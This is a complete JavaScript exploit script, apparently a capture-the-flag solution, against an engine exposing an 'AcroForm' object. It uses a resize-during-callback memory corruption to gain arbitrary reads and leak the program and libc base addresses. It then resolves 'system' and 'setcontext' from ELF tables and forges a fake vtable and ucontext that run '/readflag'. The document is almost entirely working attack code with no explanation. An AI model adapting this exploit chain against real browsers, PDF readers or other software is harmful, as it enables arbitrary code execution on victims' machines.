let conv = new ArrayBuffer(8);
let f64c = new Float64Array(conv);
let u64c = new BigUint64Array(conv);
let u8c = new Uint8Array(conv);

function u2f(x){ u64c[0]=BigInt.asUintN(64, BigInt(x)); return f64c[0]; }
function f2u(x){ f64c[0]=x; return u64c[0]; }
function hx(x){ return '0x'+BigInt.asUintN(64,x).toString(16).padStart(16,'0'); }

function p32(bytes, off){
  return BigInt(bytes[off]) | (BigInt(bytes[off+1])<<8n) |
         (BigInt(bytes[off+2])<<16n) | (BigInt(bytes[off+3])<<24n);
}
function p16(bytes, off){ return BigInt(bytes[off]) | (BigInt(bytes[off+1])<<8n); }
function p64(bytes, off){
  let r=0n;
  for(let i=7;i>=0;i--) r=(r<<8n)|BigInt(bytes[off+i]);
  return r;
}
function strQwords(s){
  let bytes=[];
  for(let i=0;i<s.length;i++) bytes.push(s.charCodeAt(i));
  bytes.push(0);
  while(bytes.length%8) bytes.push(0);
  let qs=[];
  for(let i=0;i<bytes.length;i+=8){
    let q=0n;
    for(let j=0;j<8;j++) q |= BigInt(bytes[i+j]) << (8n*BigInt(j));
    qs.push(q);
  }
  return qs;
}

const K_HIDDEN = 43;

function makeVictim(target, count) {
  let f = new AcroForm();
  f.resize(8);
  for (let i=0;i<8;i++) f.setValue(i, 10+i+0.25);

  let v = new AcroForm();
  v.resize(8);
  for (let i=0;i<8;i++) v.setValue(i, 100+i+0.25);

  v.calcAlloc(count);

  let old=0n;
  f.reset(function(i,x){
    if (i==0) f.resize(160);
    if (i==K_HIDDEN) {
      old=f2u(x);
      return u2f(target===null ? old : target);
    }
    return x;
  });
  return [v, old];
}

function nativeReadWords(addr, count) {
  let r = makeVictim(addr, count);
  let v = r[0];
  let out = new Float64Array(count);
  v.calcLoad(out);
  let res = new Array(count);
  for (let i=0;i<count;i++) res[i]=f2u(out[i]);
  return res;
}

function nativeReadBytes(addr, n) {
  let words = nativeReadWords(addr, Math.ceil(n/8));
  let bytes = new Uint8Array(words.length*8);
  for (let i=0;i<words.length;i++){
    u64c[0]=words[i];
    for(let j=0;j<8;j++) bytes[i*8+j]=u8c[j];
  }
  return bytes.slice(0,n);
}

function read64(addr){ return nativeReadWords(addr,1)[0]; }

function normPtr(x, base){
  if (x < 0x100000000000n) return base + x;
  return x;
}

function resolveElf(base, names) {
  let eh = nativeReadBytes(base, 0x40);
  let phoff = p64(eh,0x20);
  let phentsz = Number(p16(eh,0x36));
  let phnum = Number(p16(eh,0x38));

  let dyn=0n, dynsz=0n;
  let ph = nativeReadBytes(base+phoff, phentsz*phnum);

  for(let i=0;i<phnum;i++){
    let o=i*phentsz;
    let type=Number(p32(ph,o));
    if(type==2){
      dyn = base + p64(ph,o+0x10);
      dynsz = p64(ph,o+0x28);
    }
  }

  if(dyn==0n) throw 'no dynamic';

  let db = nativeReadBytes(dyn, Number(dynsz));
  let strtab=0n, symtab=0n, hashtab=0n, syment=24n, strsz=0n;

  for(let o=0;o<db.length;o+=16){
    let tag=p64(db,o);
    let val=p64(db,o+8);
    if(tag==0n) break;
    if(tag==4n) hashtab=normPtr(val,base);
    if(tag==5n) strtab=normPtr(val,base);
    if(tag==6n) symtab=normPtr(val,base);
    if(tag==10n) strsz=val;
    if(tag==11n) syment=val;
  }

  if(!strtab || !symtab || !hashtab) throw 'missing dyn tables';

  let hb = nativeReadBytes(hashtab, 8);
  let nchain = Number(p32(hb,4));
  let symBytes = nativeReadBytes(symtab, nchain*Number(syment));
  let strBytes = nativeReadBytes(strtab, Number(strsz));
  let out = {};

  for(let i=0;i<nchain;i++){
    let o=i*Number(syment);
    let st_name=Number(p32(symBytes,o));
    if(st_name<=0 || st_name>=strBytes.length) continue;

    let end=st_name;
    while(end<strBytes.length && strBytes[end]!=0) end++;

    let nm='';
    for(let j=st_name;j<end;j++) nm += String.fromCharCode(strBytes[j]);

    for (let want of names) {
      if(nm==want){
        out[want] = base + p64(symBytes,o+8);
        print('[+] '+want+' = '+hx(out[want]));
      }
    }
  }
  return out;
}

// leak PIE
let tmp = makeVictim(null, 4);
let calcptr = tmp[1];
let calc_vtable = read64(calcptr-8n);
const OFF_CALC_VTABLE = 0x1e9fcd0n;
let pie = calc_vtable - OFF_CALC_VTABLE;

print('[+] calcptr     = '+hx(calcptr));
print('[+] calc_vtable = '+hx(calc_vtable));
print('[+] pie         = '+hx(pie));

// leak libc via GOT
const GOT_LIBC_START_MAIN = 0x1f01c80n;
let libc_start = read64(pie + GOT_LIBC_START_MAIN);
print('[+] __libc_start_main = '+hx(libc_start));

let base = libc_start & ~0xfffn;
for (let i=0;i<0x1000;i++) {
  let b = nativeReadBytes(base,4);
  if (b[0]==0x7f && b[1]==0x45 && b[2]==0x4c && b[3]==0x46) break;
  base -= 0x1000n;
  if (i==0xfff) throw 'libc base not found';
}
let libc = base;
print('[+] libc        = '+hx(libc));

let syms = resolveElf(libc, ['system','setcontext']);
let system = syms['system'];
let setcontext = syms['setcontext'];
if(!system || !setcontext) throw 'resolve failed';

// final victim: write fake vtable + fake ucontext into calc buffer
let f = new AcroForm();
f.resize(8);
for(let i=0;i<8;i++) f.setValue(i, 10+i+0.25);

let v = new AcroForm();
v.resize(8);
for(let i=0;i<8;i++) v.setValue(i, 100+i+0.25);

let count = 0x300;
v.calcAlloc(count);

let finalCalc=0n;
f.reset(function(i,x){
  if (i==0) f.resize(160);
  if (i==K_HIDDEN) {
    finalCalc=f2u(x);
    return u2f(finalCalc-8n);
  }
  return x;
});

let owner = finalCalc - 8n;
print('[+] final owner = '+hx(owner));

let fake_vtable = owner + 0x280n;
let cmd = owner + 0x300n;
let fp = owner + 0x380n;
let stack = owner + 0x508n;

let payload = new Float64Array(count);
for(let i=0;i<count;i++) payload[i]=u2f(0n);

function setq(off,val){
  payload[Math.floor(off/8)] = u2f(val);
}

setq(0x00, fake_vtable); // old calc object vtable pointer

// ucontext for setcontext()
setq(0x68, cmd);         // rdi
setq(0x70, 0n);          // rsi
setq(0x88, 0n);          // rdx
setq(0xa0, stack);       // rsp, 16-byte alignment adjusted
setq(0xa8, system);      // rip after setcontext
setq(0xe0, fp);          // fpregs pointer
setq(0x1c0, 0x1f80n);    // mxcsr

setq(0x280, setcontext); // fake_vtable[0]

let qs = strQwords('/readflag');
for(let i=0;i<qs.length;i++) setq(0x300+i*8, qs[i]);

v.calcStore(payload);

print('[*] triggering...');
v.calcAlloc(1);